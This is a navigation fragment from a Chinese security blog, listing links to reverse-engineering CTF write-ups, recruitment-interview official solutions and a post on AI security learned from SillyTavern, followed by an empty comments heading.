玩酒馆摸到的 AI 安全与协议逆向](/posts/llm-security-from-sillytavern)[同目录下一篇 · NEXT →

初夏五道逆向实战 WP](/posts/wp-2026-06-five-reverse-challenges)

## >_RELATED NOTES

[招新与命题官解09-21

ZYPC-SEC 2026 一面官解

#Writeup#Reverse](/posts/wp-2026-09-lab-first-interview "ZYPC-SEC 2026 招新「一面」完整官解与知识点讲解")[比赛与刷题 WP12-30

长城杯 2026 RE 题解

#Writeup#Reverse](/posts/wp-2026-12-ccb-ciscn-prelim-reverse "2026 长城杯初赛 Reverse 题解：七道逆向与一扇差点推开的迷宫门")[招新与命题官解10-18

ZYPC-SEC 2026 二面官解

#Writeup#Reverse](/posts/wp-2026-10-lab-second-interview "ZYPC-SEC 2026 招新「二面」逆向三题官解与 PE 原理讲解")

## >_COMMENTS
